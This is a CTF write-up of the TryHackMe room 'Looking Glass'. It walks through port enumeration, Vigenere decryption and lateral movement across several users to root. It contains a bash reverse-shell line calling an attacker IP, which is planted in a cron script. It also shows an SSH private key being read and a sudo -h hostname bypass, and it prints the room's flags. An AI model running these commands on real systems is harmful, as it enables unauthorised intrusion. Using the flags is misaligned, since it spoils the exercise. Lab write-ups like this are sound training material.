---
tags:
  - CTF
  - TryHackMe
  - writeup
  - cronjob
  - lateral-movement
  - linux
  - privesc
  - ssh
  - sudo
  - vigenere
  - wonderland
  - vigenere-cipher
  - cronjob-chaining
  - sudo-host-bypass
difficulty: Medium
platform: TryHackMe
date: 2026-03-25
status: Pwned ✅
---

# Looking Glass — TryHackMe

## Room Info
- **Platform:** TryHackMe
- **Difficulty:** Medium
- **Category:** SSH / Vigenere Cipher / Cronjob Chaining / Sudo Host Bypass
- **Link:** https://tryhackme.com/r/room/lookingglass
- **Creator:** NinjaJc01
- **Series:** Sequel to Wonderland

---

## Summary

Alice in Wonderland-themed box with a wild enumeration phase. Hundreds of Dropbear SSH ports (9000-13999) respond with "Higher" or "Lower" hints, but the directions are **mirrored** (reversed). Binary search through the ports finds the correct one, which presents a Vigenere-encrypted Jabberwocky poem. Decrypting it yields a secret that, when entered, returns SSH credentials for `jabberwock`. From there, lateral movement chains through four users: jabberwock → tweedledum (cronjob reverse shell on reboot) → humptydumpty (hash cracking + hex decode) → alice (SSH key access via permissive directory perms) → root (sudo with `-h` hostname bypass on a reversed hostname).

---

## Flags

| Question | Answer |
|----------|--------|
| User Flag | `thm{65d3710e9d75d5f346d2bac669119a23}` |
| Root Flag | `thm{bc2337b6f97d057b01da718ced6ead3f}` |

---

## Enumeration

### Port Scan

```bash
nmap -p- -Pn <TARGET_IP>
```

Hundreds of open ports:
- **22** -- OpenSSH 7.6p1 (real SSH, used later for login)
- **9000-13999** -- Dropbear SSHD instances (the puzzle)

### The Port Puzzle -- Mirrored Binary Search

Connecting to any Dropbear port returns either "Higher" or "Lower" then disconnects:

```bash
ssh root@<TARGET_IP> -p 9000
# Lower

ssh root@<TARGET_IP> -p 13000
# Higher
```

> [!warning] The Mirror Trick
> The room hint says "A looking glass is a mirror" and references O(log n). The responses are **reversed**: "Lower" means go higher, "Higher" means go lower. Binary search with inverted logic finds the correct port.

**Automation script:**
```bash
#!/bin/bash
LOW=9000
HIGH=13999
while [ $LOW -le $HIGH ]; do
    MID=$(( (LOW + HIGH) / 2 ))
    RESULT=$(ssh -o StrictHostKeyChecking=no root@$1 -p $MID 2>/dev/null | head -1)
    echo "Port $MID: $RESULT"
    if echo "$RESULT" | grep -q "Higher"; then
        HIGH=$(( MID - 1 ))  # Mirror: Higher means go lower
    elif echo "$RESULT" | grep -q "Lower"; then
        LOW=$(( MID + 1 ))   # Mirror: Lower means go higher
    else
        echo "FOUND: Port $MID"
        break
    fi
done
```

> [!note] Port Changes on Reboot
> The correct port changes every time the machine restarts. The binary search approach is required each time.

### The Jabberwocky Challenge

The correct port presents a Vigenere-encrypted version of the Jabberwocky poem and prompts for a secret:

```
You've found the real service.
Solve the challenge to get access to the box
Jabberwocky
'Mdes mgplmmz, cvs alv lsmtsn aowil ...
```

### Vigenere Decryption

The ciphertext follows the structure of Lewis Carroll's "Jabberwocky" poem. Since we know the plaintext, the key can be derived:

**Method:** Use CyberChef Vigenere Decode with the known plaintext as the key against the ciphertext. The repeating key pattern is revealed (starts with `thea...`). Alternatively, use an online Vigenere brute-forcer with max key length set to ~20.

Entering the decrypted secret at the SSH prompt returns credentials:

```
jabberwock:<PASSWORD>
```

---

## Initial Foothold -- SSH as jabberwock

```bash
ssh jabberwock@<TARGET_IP> -p 22
```

The user flag is in jabberwock's home directory but **reversed** (mirror theme):

```bash
cat /home/jabberwock/user.txt
# (reversed string -- reverse it to get the flag)
echo "<reversed_string>" | rev
```

### Key Observations

```bash
# Users on the system
ls /home/
# alice  humptydumpty  jabberwock  tryhackme  tweedledee  tweedledum

# Crontab reveals reboot trigger
cat /etc/crontab
# @reboot tweedledum /home/jabberwock/twasBrillig.sh

# jabberwock can reboot as root
sudo -l
# (ALL) NOPASSWD: /sbin/reboot
```

The cronjob runs `/home/jabberwock/twasBrillig.sh` as **tweedledum** on reboot. Jabberwock owns this script AND can trigger a reboot via sudo.

---

## Lateral Movement -- jabberwock → tweedledum

### Cronjob Abuse

Replace the script content with a reverse shell:

```bash
echo "bash -i >& /dev/tcp/<ATTACKER_IP>/4444 0>&1" > /home/jabberwock/twasBrillig.sh
```

Start a listener:
```bash
nc -lnvp 4444
```

Trigger the reboot:
```bash
sudo /sbin/reboot
```

> [!warning] Machine Restart
> The reboot kills your current session and resets the Dropbear port puzzle. Your listener should catch the tweedledum shell within ~30 seconds of the machine coming back up.

```
tweedledum@looking-glass:~$ id
uid=1002(tweedledum) gid=1002(tweedledum) groups=1002(tweedledum)
```

### tweedledum Enumeration

```bash
cat /home/tweedledum/humptydumpty.txt
```

Contains a list of SHA-256 hashes. Most crack via CrackStation. The last entry isn't a hash at all -- it's hex-encoded:

```bash
echo "7468652070617373776f7264206973207a797877767574737271706f6e6d6c6b" | xxd -r -p
# the password is zyxwvutsrqponmlk
```

### tweedledum → tweedledee (optional)

```bash
sudo -l
# (tweedledee) NOPASSWD: /bin/bash

sudo -u tweedledee /bin/bash
```

This lateral move to tweedledee doesn't lead anywhere useful. The humptydumpty password is the real path forward.

---

## Lateral Movement -- tweedledum → humptydumpty

```bash
su humptydumpty
# Password: zyxwvutsrqponmlk
```

### humptydumpty → alice

Alice's home directory has unusual permissions:

```bash
ls -la /home/
# drwx--x--x 6 alice alice 4096 ... alice
```

The `--x` (execute) permission means you can `cd` into it and access files by name, but can't `ls` the directory. The `.ssh` directory is accessible:

```bash
cat /home/alice/.ssh/id_rsa
```

Copy the private key to your attacker machine and SSH in:

```bash
chmod 600 alice_id_rsa
ssh -i alice_id_rsa alice@<TARGET_IP>
```

---

## Privilege Escalation -- alice → root (Sudo Host Bypass)

### Sudoers Configuration

```bash
cat /etc/sudoers.d/alice
# alice ssalg-gnikool = (root) NOPASSWD: /bin/bash
```

This means alice can run `/bin/bash` as root, but **only when the hostname is `ssalg-gnikool`**. That's `looking-glass` reversed (mirror theme again).

### The -h Flag Trick

The `sudo -h` flag allows specifying a hostname for the sudo check:

```bash
sudo -h ssalg-gnikool /bin/bash

root@looking-glass:~# id
uid=0(root) gid=0(root) groups=0(root)
```

### Root Flag

```bash
cat /root/root.txt
# (reversed string -- reverse it)
echo "<reversed_string>" | rev
```

> [!note] Reversed Flags
> Both user.txt and root.txt contain reversed strings. Run them through `rev` to get the actual flag values.

---

## Dead Ends

| Approach | Why It Failed |
|----------|---------------|
| Connecting to Dropbear ports literally (following Higher/Lower at face value) | Directions are mirrored, leads to infinite oscillation |
| ROT13 on the Jabberwocky cipher | It's Vigenere, not a simple rotation cipher |
| Cracking all SHA-256 hashes from humptydumpty.txt | Most crack but the password is in the hex-encoded last entry, not a hash at all |
| tweedledee lateral move | sudo to tweedledee's bash exists but leads nowhere useful |
| Trying to `ls` alice's home directory as humptydumpty | Directory has `--x` not `r-x`, can't list but can access known paths |

---

## Bad Habits This Room Catches

> [!danger] **`cat /etc/crontab` — Check for @reboot Cronjobs**
> The entire lateral movement from `jabberwock` to `tweedledum` depends on an `@reboot` cron entry that runs `/home/jabberwock/twasBrillig.sh` as `tweedledum`. Most beginners check `crontab -l` (current user only) and miss the system-wide `/etc/crontab`. Worse, `@reboot` jobs only fire on restart, so they won't appear in process listings during normal operation. Always read `/etc/crontab`, `/etc/cron.d/*`, and every user's `/var/spool/cron/` — not just your own crontab.

> [!danger] **`ls -la /home/` — Check Directory Permissions on Every User's Home**
> Alice's home directory has `--x` (execute-only) permissions for group/other. This is the signal that you can traverse into it and grab known files like `.ssh/id_rsa`, even though `ls` on the directory fails. Most people see "Permission denied" on `ls` and walk away. The `--x` permission specifically allows access by exact path — always try `.ssh/id_rsa`, `.bash_history`, `.bashrc` even when you can't list.

> [!danger] **`cat /etc/sudoers.d/*` — Read All Sudoers Drop-in Files**
> Alice's sudo rule is in `/etc/sudoers.d/alice`, not the main `/etc/sudoers` file. Running `sudo -l` reveals it, but understanding the *hostname restriction* (`ssalg-gnikool`) requires actually reading the file. Many beginners see "user is not allowed to run sudo" and give up, not realizing the restriction is a hostname check that can be bypassed with `sudo -h`.

---

## Don't Walk Into This

> [!warning] **Following Higher/Lower Port Hints at Face Value**
> The Dropbear SSH ports respond with "Higher" and "Lower," and the instinct is to follow them literally — go higher when told higher, lower when told lower. But the room name is "Looking Glass" (a mirror), and the O(log n) hint tells you it's binary search. The directions are *reversed*. If you follow them literally, you oscillate forever between two ports. When a room has a thematic gimmick, apply it to *everything* — especially puzzle mechanics.

> [!warning] **Cracking Every Hash Before Checking If It's Actually a Hash**
> The `humptydumpty.txt` file contains SHA-256 hashes that crack on CrackStation — except the last entry, which is hex-encoded plaintext (`the password is zyxwvutsrqponmlk`). The instinct is to throw everything at hashcat/john. But if one entry is a different length, doesn't crack with common wordlists, or has a suspiciously uniform character distribution, try `xxd -r -p` or CyberChef "From Hex" first. Not everything that looks like a long hex string is a hash.

> [!warning] **Taking the tweedledee Lateral Move Because It Exists**
> `tweedledum` has `sudo -u tweedledee /bin/bash`. The instinct is "I can move laterally, so I should." But tweedledee is a dead end — no useful files, no additional sudo, no group memberships. The real path forward is the cracked password for `humptydumpty`. Just because a lateral move *exists* doesn't mean it *advances* the attack. Evaluate what each user gives you access to before committing.

---

## Key Lessons

> [!tip] Binary Search on Port Ranges
> When hundreds of ports give directional hints, think binary search. The O(log n) hint in the room description is a direct reference. Automate it with a script rather than doing it manually.

> [!tip] Mirror/Reversal Theme
> When a room has a thematic gimmick (mirrors, reversal), apply it everywhere: port directions are reversed, flags are reversed strings, the sudo hostname is reversed. Recognizing the pattern early saves time.

> [!tip] Execute-Only Directory Permissions (--x)
> `chmod 711` (or `--x` for group/other) on a directory means you can traverse into it and access files by exact name, but you can't list its contents. Always try accessing known paths like `.ssh/id_rsa` even if `ls` fails.

> [!tip] sudo -h Hostname Bypass
> If a sudoers entry restricts execution to a specific hostname, `sudo -h <hostname>` can satisfy that check. This is a rarely seen but legitimate privesc technique worth remembering for certs.

> [!tip] Cronjob + Reboot Chaining
> When a cronjob runs another user's script on reboot, and you can both edit the script AND trigger a reboot via sudo, that's a two-link chain to lateral movement. Check both `/etc/crontab` and `sudo -l` and look for connections between them.

> [!tip] Hex vs Hash
> Not everything that looks like a long hex string is a hash. If CrackStation can't crack it and it's a different length than the others, try `xxd -r -p` or CyberChef "From Hex" before spending time on hashcat.

---


---

## Lessons Learned

**Rabbit holes are part of the process** — documenting what didn't work is as valuable as what did.

**Privilege escalation** — always enumerate SUID binaries, sudo permissions, and cron jobs systematically.

**SSH key hygiene** — private keys with weak permissions or left in accessible locations enable lateral movement.

## Tools Used

- `nmap`, `rustscan`
- Custom bash script (binary search port finder)
- CyberChef (Vigenere decryption, hex decode)
- CrackStation (SHA-256 hash cracking)
- `nc` (reverse shell listener)
- `ssh`, `scp`
- LinPEAS

---

## Tags

#ctf #thm #tryhackme #ssh #vigenere #cronjob #sudo #lateral-movement #privesc #linux #wonderland

---

*TryHackMe — Looking Glass | Pwned*
